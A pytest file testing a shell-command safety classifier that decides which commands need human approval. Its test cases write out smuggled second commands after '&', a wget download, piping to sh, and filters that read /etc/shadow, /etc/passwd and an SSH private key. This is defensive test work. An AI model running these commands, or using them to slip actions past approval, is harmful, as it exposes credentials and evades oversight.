"""A safe-looking command must not carry a second command or a file access past approval.

``&`` runs one command in the background and starts the next, like ``;``. A pipe
filter that names a file reads it, and ``sort -o`` / ``uniq IN OUT`` write one. All of
these need approval now, while the usual read-only pipelines stay safe.
"""
import pytest

from tools.executor import SafeExecutor, _filter_is_read_only


def classify(command: str) -> str:
    return SafeExecutor()._classify(command)


@pytest.mark.parametrize(
    "command",
    [
        "kubectl get pods & touch /tmp/x",
        "kubectl get pods &touch /tmp/x",
        "kubectl get pods& touch /tmp/x",
        "df -h & wget http://example.invalid/a -O /tmp/a",
        "uptime & id",
        "kubectl get pods | grep x & id",
        "kubectl get pods |& sh",
        "kubectl get pods\rtouch /tmp/x",
    ],
)
def test_a_lone_ampersand_separates_commands(command):
    assert classify(command) == "requires_approval"


@pytest.mark.parametrize(
    "command",
    [
        "kubectl get pods | sort -o /tmp/x",
        "kubectl get pods | sort -o/tmp/x",
        "kubectl get pods | sort -ro/tmp/x",
        "kubectl get pods | sort --output=/tmp/x",
        "kubectl get pods | sort --out=/tmp/x",
        "kubectl get pods | sort --compress-program=sh",
        "kubectl get pods | sort -T /tmp",
        "kubectl get pods | uniq - /tmp/x",
        "kubectl get pods | wc --files0-from=/tmp/list",
    ],
)
def test_filters_that_write_files_or_run_programs_need_approval(command):
    assert classify(command) == "requires_approval"


@pytest.mark.parametrize(
    "command",
    [
        "kubectl get pods | head /etc/shadow",
        "kubectl get pods | tail -n 5 /etc/shadow",
        "kubectl get pods | grep x /etc/shadow",
        "kubectl get pods | grep -e x /etc/shadow",
        "kubectl get pods | grep -r key /root",
        "kubectl get pods | grep -rn key",
        "kubectl get pods | grep -f /etc/shadow",
        "kubectl get pods | grep --include=*.pem -R key /",
        "kubectl get pods | cut -f1 /etc/passwd",
        "kubectl get pods | column -t /etc/passwd",
        "kubectl version | jq . /etc/passwd",
        "kubectl version | jq --rawfile k /root/.ssh/id_rsa .",
        "kubectl version | jq --slurpfile k /etc/passwd .",
        "kubectl version | jq -f /tmp/program.jq",
        "kubectl version | jq -L /tmp .",
        "kubectl get pods | less",
        "kubectl get pods | grep 'unterminated",
    ],
)
def test_filters_that_read_files_need_approval(command):
    assert classify(command) == "requires_approval"


@pytest.mark.parametrize(
    "command",
    [
        "kubectl get pods -A | grep CrashLoop",
        "kubectl get pods | grep -A 3 -B2 -i error",
        "kubectl get pods | grep -v Running | grep -c Error",
        "kubectl get pods | grep -e foo -e bar",
        "kubectl get pods | grep -- -dash-pattern",
        "kubectl get pods | egrep -i 'crash.*oom'",
        "journalctl -u nginx -n 200 | tail -50",
        "journalctl -u nginx | tail -n5",
        "ps aux --sort=-%cpu | head -20",
        "ps aux | head --lines=5",
        "docker ps -a | grep -v Up | wc -l",
        "kubectl get pods | sort -k2 -n | uniq -c | head -n 5",
        "kubectl get pods | sort -t , -k 2",
        "kubectl get pods | cut -d ' ' -f1 | sort -u",
        "kubectl get pods | column -t",
        "kubectl get pods -o json | jq '.items[].metadata.name'",
        "kubectl get pods -o json | jq -r .items",
        "kubectl get pods -o json | jq --arg n web .items",
    ],
)
def test_read_only_pipelines_stay_safe(command):
    assert classify(command) == "safe"


def test_ampersands_inside_and_and_still_rank_by_the_worst_part():
    assert classify("kubectl get pods && kubectl rollout restart deployment/api") == "allowed"
    assert classify("kubectl get pods & kubectl rollout restart deployment/api") == "allowed"
    assert classify("kubectl get pods & kubectl delete pod x") == "blocked"


def test_unknown_filter_is_not_read_only():
    assert not _filter_is_read_only("awk '{print $1}'")
    assert not _filter_is_read_only("")


@pytest.mark.asyncio
async def test_a_backgrounded_command_does_not_run_without_approval():
    ran = []

    class Recording(SafeExecutor):
        async def _exec(self, command, host=None, **_):
            ran.append(command)
            return {"success": True, "stdout": "", "returncode": 0}

    executor = Recording()
    executor.auto_apply = False
    result = await executor.run_safe("kubectl get pods & touch /tmp/pwned")
    assert ran == []
    assert result["requires_approval"] is True
